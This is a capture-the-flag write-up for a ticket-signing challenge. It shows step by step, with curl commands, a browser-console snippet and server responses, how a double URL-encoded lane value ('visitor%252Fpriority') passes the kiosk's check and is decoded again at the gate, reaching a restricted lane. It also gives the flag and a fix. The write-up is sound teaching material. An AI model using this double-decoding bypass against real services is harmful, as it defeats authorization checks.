# The Queue Is a Mobius Strip Writeup

## Overview

The Waterfront Queue hands out signed visitor tickets at a kiosk and checks them at a gate. The kiosk only issues `visitor` lanes, but the lane board says a `visitor/priority` lane is open. The description tells us the ticket got there "without a bad signature" and asks where the kiosk and gate disagree. The answer is URL decoding: the kiosk signs a lane after one round of decoding, and the gate decodes it once more after checking the signature.

## Looking around

The landing page is a single paragraph:

```html
<h1>Waterfront Queue</h1><p>Use /issue?name=guest&amp;lane=visitor and present the ticket at /gate?ticket=...</p><p>Kiosk labels are signed as received. The gate normalizes the saved label before routing.</p><p><a href='/lanes'>Lane status board</a></p>
```

The lane status board lists three lanes:

```sh
$ curl -s http://<CHALLENGE_HOST>:22008/lanes
{"visitor": "open", "visitor/express": "retired", "visitor/priority": "open"}
```

So the goal is a ticket the gate reads as `visitor/priority`. Note the two phrases on the landing page: labels are signed "as received", and the gate "normalizes" them afterwards.

## A normal ticket

Asking for an ordinary visitor ticket returns the ticket plus the lane the kiosk saw (`kiosk_lane`):

```sh
$ curl -s 'http://<CHALLENGE_HOST>:22008/issue?name=solver&lane=visitor'
{"ticket": "eyJuYW1lIjoic29sdmVyIiwibGFuZSI6InZpc2l0b3IifQ.0Tih3BTs4H16QjAeQck4U9ewIyuzpUq4h4btdYt4GZc", "kiosk_lane": "visitor"}
```

The ticket is `base64url(JSON).base64url(HMAC)`. The first half decodes to `{"name":"solver","lane":"visitor"}`. The signature is an HMAC with a server-side key, so we can't edit the JSON ourselves: changing the body gives `{"error": "invalid ticket"}`. Presenting the ticket unchanged at the gate works, but there's no flag:

```sh
$ curl -s 'http://<CHALLENGE_HOST>:22008/gate?ticket=eyJuYW1lIjoic29sdmVyIiwibGFuZSI6InZpc2l0b3IifQ.0Tih3BTs4H16QjAeQck4U9ewIyuzpUq4h4btdYt4GZc'
{"name": "solver", "gate_lane": "visitor", "admitted": true}
```

## Asking for the priority lane

The kiosk refuses a slash, and it also refuses a URL-encoded slash. The web server decodes `%2F` into `/` before the kiosk's check runs:

```sh
$ curl -s 'http://<CHALLENGE_HOST>:22008/issue?name=solver&lane=visitor/priority'
{"error": "only visitor lanes without path separators are issued publicly"}
$ curl -s 'http://<CHALLENGE_HOST>:22008/issue?name=solver&lane=visitor%2Fpriority'
{"error": "only visitor lanes without path separators are issued publicly"}
```

The page said the gate _normalizes_ the saved label, which suggests a second decode on the gate side. If so, we want the kiosk to sign the literal text `visitor%2Fpriority`. To get that through the first decode, we encode the `%` itself as `%25`:

```sh
$ curl -s 'http://<CHALLENGE_HOST>:22008/issue?name=solver&lane=visitor%252Fpriority'
{"ticket": "eyJuYW1lIjoic29sdmVyIiwibGFuZSI6InZpc2l0b3IlMkZwcmlvcml0eSJ9.BlCI5ZiNED-V6V9iJYBfl5uL3mdGX7mcYMesO3qtprE", "kiosk_lane": "visitor%2Fpriority"}
```

`kiosk_lane` shows what happened. `%25` became `%`, leaving `visitor%2Fpriority`. That has no slash, so the kiosk signed it. The ticket body confirms the signed value:

```sh
$ echo eyJuYW1lIjoic29sdmVyIiwibGFuZSI6InZpc2l0b3IlMkZwcmlvcml0eSJ9 | base64 -d
{"name":"solver","lane":"visitor%2Fpriority"}
```

(The body is unpadded base64url. This one happens to be a multiple of 4 characters long. For other names you may need to add `=` padding, or swap `-`/`_` for `+`/`/`, before `base64 -d` accepts it.)

## Getting the flag

Present that ticket unchanged. The gate checks the HMAC over the exact bytes the kiosk signed, which pass. Then it URL-decodes the lane, turning `visitor%2Fpriority` into `visitor/priority`:

```sh
$ curl -s 'http://<CHALLENGE_HOST>:22008/gate?ticket=eyJuYW1lIjoic29sdmVyIiwibGFuZSI6InZpc2l0b3IlMkZwcmlvcml0eSJ9.BlCI5ZiNED-V6V9iJYBfl5uL3mdGX7mcYMesO3qtprE'
{"name": "solver", "gate_lane": "visitor/priority", "admitted": true, "flag": "CYBLTZ2026{d0ubL3_d3c0d3_5k1pp3d_7h3_l1n3}"}
```

The ticket only works on the instance that issued it, because the signature depends on that server's key. Request your own ticket instead of copying the one above.

The same steps work in a browser. Open `/issue?name=solver&lane=visitor%252Fpriority` in the address bar, copy the `ticket` value, then open `/gate?ticket=<ticket>`. You can also run this in the console (F12 → Console) on the challenge page:

```javascript
const issued = await fetch("/issue?name=solver&lane=visitor%252Fpriority").then(
	(r) => r.json(),
);
await fetch("/gate?ticket=" + encodeURIComponent(issued.ticket)).then((r) =>
	r.json(),
);
```

The retired lane on the board is a red herring. `visitor%252Fexpress` also gets signed and decoded, but the gate answers `{"name": "solver", "gate_lane": "visitor/express", "admitted": false}`.

## Why it works

The HMAC is fine. The bug is that two components interpret the same value differently:

```text
request query           visitor%252Fpriority
after query decoding    visitor%2Fpriority     <- kiosk checks for "/" and signs this
gate verifies           visitor%2Fpriority     <- signature matches
gate decodes again      visitor/priority       <- authorization uses this
```

A signature proves who produced a string, not how the next component will read it. The fix is to validate and authorize the same canonical value: decode exactly once, before signing, and never decode again after verifying.

## Flag

```text
CYBLTZ2026{d0ubL3_d3c0d3_5k1pp3d_7h3_l1n3}
```
